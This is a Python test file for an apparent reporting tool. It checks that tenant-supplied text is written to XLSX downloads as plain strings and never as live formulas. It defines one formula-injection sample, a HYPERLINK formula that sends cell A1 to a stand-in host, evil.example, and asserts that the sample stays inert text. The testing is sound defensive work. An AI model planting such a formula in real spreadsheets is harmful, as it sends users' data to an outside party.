"""Tenant-supplied text must never become a live formula in an XLSX download."""

from datetime import UTC, datetime
from io import BytesIO

from openpyxl import Workbook, load_workbook

from officesentry.reports import data_reports
from officesentry.reports.safe_xlsx import cell

EVIL = '=HYPERLINK("https://evil.example/?"&A1,"Click")'


def test_formula_text_is_stored_as_text():
    wb = Workbook(write_only=True)
    ws = wb.create_sheet("Users")
    ws.append([cell(ws, v) for v in (EVIL, "+1", "plain", 3)])
    out = BytesIO()
    wb.save(out)
    first, *rest = next(load_workbook(BytesIO(out.getvalue())).active.iter_rows())
    assert first.data_type == "s" and first.value == EVIL
    assert [c.value for c in rest] == ["+1", "plain", 3]


def test_detail_report_download_has_no_formulas():
    report = data_reports.DataReport("users", "Users", "", {"name": "Alpha"}, datetime.now(UTC))
    section = data_reports.Section("Users", ["Name", "Count"])
    section.add([EVIL, 2])
    report.sections.append(section)
    report.tiles.append(data_reports.Tile(EVIL, EVIL))
    wb = load_workbook(BytesIO(data_reports.to_xlsx(report)))
    assert not [c for s in wb.worksheets for row in s.iter_rows() for c in row if c.data_type == "f"]
    ws = wb["Users"]
    assert ws["A2"].value == EVIL and ws["A2"].data_type == "s"
    assert ws["B2"].value == 2
